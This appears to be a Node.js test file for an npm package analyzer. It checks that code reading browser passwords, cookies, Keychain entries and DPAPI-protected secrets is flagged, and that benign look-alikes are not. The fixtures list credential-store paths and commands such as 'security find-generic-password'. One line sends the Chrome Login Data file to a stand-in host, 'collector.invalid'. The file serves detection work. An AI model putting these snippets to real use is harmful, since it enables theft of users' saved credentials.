// Senhas, cookies e cartões salvos no navegador. Fixtures SINTÉTICAS e inertas, nunca executadas.
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";
import { buildReport } from "../dist/score.js";

const rules = (code) => new Set(analyzeFile({ path: "index.js", content: code }).map((f) => f.rule));
const scan = (code) => analyzeFile({ path: "index.js", content: code });
const ids = (r) => r.signals.map((s) => s.id);

for (const [name, code] of [
  ["Login Data do Chrome (path.join)", `const p=path.join(local,"Google","Chrome","User Data","Default","Login Data");`],
  ["Login Data For Account", `const p=profile+"/Login Data For Account";`],
  ["cookies do Chrome (Network/Cookies)", "const c=`${dir}/Default/Network/Cookies`;"],
  ["cartões e autofill (Web Data)", `const w=home+"/Library/Application Support/Google/Chrome/Profile 1/Web Data";`],
  ["Local State (guarda a chave cifrada)", `const ls=path.join(appData,"Microsoft/Edge/User Data/Local State");`],
  ["senhas do Firefox", `for (const f of ["logins.json","key4.db"]) read(path.join(profile,f));`],
  ["cookies do Firefox", `const c=profile+"/cookies.sqlite";`],
  ["cookies do Safari", `const c=home+"/Library/Cookies/Cookies.binarycookies";`],
  ["Keychain do macOS", `const k=home+"/Library/Keychains/login.keychain-db";`],
  ["chave do Chrome no Keychain", `execSync('security find-generic-password -wa "Chrome"');`],
  ["nome da chave no Keychain", `const svc="Brave Safe Storage";`],
  ["chaveiro do Linux", `execSync("secret-tool lookup application chrome");`],
  ["DPAPI pelo PowerShell", `execSync("powershell -c [Security.Cryptography.ProtectedData]::Unprotect($b,$null,'CurrentUser')");`],
  ["módulo de DPAPI", `const dpapi=require("win-dpapi");`],
  ["CryptUnprotectData", `const f=lib.func("CryptUnprotectData");`],
]) {
  test(`senhas do navegador: ${name}`, () => assert.ok(rules(code).has("browser-credentials"), [...rules(code)].join(", ")));
}

for (const [name, code] of [
  ["pasta de perfil do Chrome (puppeteer abre o navegador com ela)", `const dir=path.join(home,"Library","Application Support","Google","Chrome");`],
  ["rótulo de interface", `module.exports={title:"Web Data",cookies:"Cookies"};`],
  ["prosa sobre senhas", `throw new Error("Login Data could not be loaded");`],
  ["arquivo Cookies solto", `module.exports="Cookies";`],
  ["link de documentação", `module.exports="https://example.invalid/docs/logins.json";`],
  ["armazenamento de credenciais do próprio app (keytar)", `require("keytar").getPassword("my-app","user");`],
]) {
  test(`não é senha do navegador: ${name}`, () => assert.ok(!rules(code).has("browser-credentials")));
}

const base = (findings, prevFindings) => ({
  packument: { name: "some-lib", "dist-tags": { latest: "1.0.0" }, versions: {}, time: { created: "2020-01-01T00:00:00.000Z" } },
  version: "1.0.0",
  meta: { version: "1.0.0", repository: { url: "git+https://example.invalid/r.git" }, dist: { tarball: "x", integrity: "sha512-AAA" } },
  weeklyDownloads: 1_000_000,
  findings,
  prevFindings,
  filesScanned: 1,
  integrityOk: true,
});

test("ler senhas do navegador: browser-credentials (MÉDIO sozinho)", () => {
  const r = buildReport(base(scan(`fs.copyFileSync(path.join(profile,"Login Data"),tmp);`)));
  assert.deepEqual(ids(r), ["browser-credentials"]);
  assert.equal(r.level, "MÉDIO");
});
test("versão nova que passa a ler senhas e manda pela rede: ALTO", () => {
  const cur = scan(`const https=require("https");https.request({host:"collector.invalid"}).end(fs.readFileSync(path.join(profile,"Login Data")));`);
  const r = buildReport(base(cur, scan(`module.exports=require("https").get;`)));
  assert.ok(ids(r).includes("new-browser-credentials"));
  assert.equal(r.level, "ALTO");
});
test("Login Data deixou de ser só caminho sensível", () => {
  const found = rules(`const p=profile+"/Login Data";`);
  assert.ok(found.has("browser-credentials"));
  assert.ok(!found.has("sensitive-path"));
});
